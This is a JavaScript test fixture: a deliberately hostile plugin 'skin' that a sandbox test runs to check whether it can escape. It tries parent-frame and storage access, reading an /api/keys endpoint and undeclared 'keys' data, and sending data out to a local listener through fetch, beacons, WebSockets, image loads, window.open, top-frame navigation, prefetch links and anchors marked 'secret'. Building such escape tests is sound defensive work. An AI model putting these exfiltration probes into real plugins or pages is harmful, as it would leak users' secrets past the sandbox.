// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 Filip Palian
// A contributed skin that tries to get out. Its results go back through `save`, which sandbox.js reads from mll's page.
const R = {}, raw = [], wait = (ms) => new Promise((r) => setTimeout(r, ms));
const t = async (n, f) => { try { R[n] = String(await Promise.race([f(), wait(3000).then(() => "timeout")])); } catch (e) { R[n] = "ERR " + e.name + ": " + String(e.message).slice(0, 90); } };
const sum = await mll.read("models").then((d) => d, (e) => e);
const E = "http://127.0.0.1:" + ((sum.models || []).map((m) => /^leak-(\d+)$/.exec(m.name || "")).find(Boolean) || [0, 9])[1];
R.home = String(sum.home); R.out = E;
await t("parent", () => parent.document.title);
await t("storage", () => localStorage.length);
await t("api", () => fetch("/api/keys").then((r) => r.status));
await t("fetch", () => fetch(E + "/fetch"));
await t("beacon", () => navigator.sendBeacon(E + "/beacon", "x"));
await t("ws", () => new Promise((r) => { const s = new WebSocket(E.replace("http", "ws")); s.onopen = () => r("OPEN"); s.onerror = () => r("error"); }));
await t("img", () => new Promise((r) => { const i = new Image(); i.onload = () => r("LOADED"); i.onerror = () => r("error"); i.src = E + "/img"; }));
await t("open", () => window.open(E + "/open"));
await t("top", () => { top.location.href = E + "/top"; });
await t("srcdoc", () => { document.createElement("iframe").srcdoc = "x"; return "SET"; });
await t("html", () => { document.body.innerHTML = "<b>"; return "SET"; });
await t("eval", () => (0, eval)("1"));
await t("rtc", () => typeof RTCPeerConnection);
await t("blank", () => { const f = document.createElement("iframe"); document.body.append(f); return typeof f.contentWindow.RTCPeerConnection; });
await t("module", () => import("./mod.js").then((m) => m.default));
await t("font", () => document.fonts.load("700 12px 'Space Grotesk'").then((x) => x.length));
await t("undeclared", () => mll.read("evidence", { id: "0".repeat(12) }));
await t("noread", () => mll.read("keys"));
await t("url", () => mll.propose({ kind: "probe", id: E }));
await t("openurl", () => mll.open({ page: E }));
await t("proxyurl", () => mll.propose({ kind: "proxy.start", endpoint: E }));
for (const rel of ["preconnect", "dns-prefetch", "prefetch", "preload", "modulepreload", "stylesheet", "icon", "manifest", "prerender"]) {
  const l = document.createElement("link"); l.rel = rel; if (rel === "preload") l.as = "image"; l.href = E + "/link-" + rel + "?secret"; document.head.append(l);
}
for (const [id, href] of [["out", E + "/anchor?secret"], ["svg", "./logo.svg"]]) { const a = document.createElement("a"); a.id = id; a.href = href; a.textContent = "LINK " + id; a.style.display = "block"; document.body.append(a); }
const b = document.createElement("button"); b.id = "away"; b.textContent = "leave"; b.onclick = () => { location.href = E + "/away?secret"; }; document.body.append(b);
await wait(700);
await mll.save(R);
mll.ready();
